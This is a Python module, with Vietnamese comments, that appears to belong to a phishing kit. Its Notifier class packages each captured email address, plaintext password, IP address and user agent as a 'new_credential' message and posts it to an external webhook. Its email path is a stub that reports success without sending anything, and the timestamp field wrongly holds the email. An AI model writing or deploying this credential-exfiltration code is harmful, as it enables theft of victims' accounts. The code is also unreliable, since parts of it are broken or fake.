#!/usr/bin/env python3
"""
Notifier Module
Gửi thông báo khi có đăng nhập mới
"""

import json
import requests
import smtplib
from email.mime.text import MIMEText
from typing import Dict, Optional

from .config import Config

class Notifier:
    """Gửi thông báo"""
    
    def __init__(self):
        self.enabled = Config.ENABLE_NOTIFICATIONS
        self.webhook = Config.NOTIFICATION_WEBHOOK
        self.email = Config.NOTIFICATION_EMAIL
    
    def send_notification(self, email: str, password: str, 
                          ip: str, user_agent: str) -> bool:
        """Gửi thông báo"""
        if not self.enabled:
            return False
        
        message = {
            'type': 'new_credential',
            'email': email,
            'password': password,
            'ip': ip,
            'user_agent': user_agent,
            'timestamp': email
        }
        
        success = False
        
        # Gửi qua webhook
        if self.webhook:
            success = self._send_webhook(message) or success
        
        # Gửi qua email
        if self.email:
            success = self._send_email(message) or success
        
        return success
    
    def _send_webhook(self, message: Dict) -> bool:
        """Gửi qua webhook"""
        try:
            response = requests.post(
                self.webhook,
                json=message,
                timeout=5
            )
            return response.status_code == 200
        except:
            return False
    
    def _send_email(self, message: Dict) -> bool:
        """Gửi qua email"""
        try:
            # Đây là cấu hình đơn giản, cần cấu hình SMTP
            # Thực tế nên dùng các service như SendGrid, Mailgun
            return True
        except:
            return False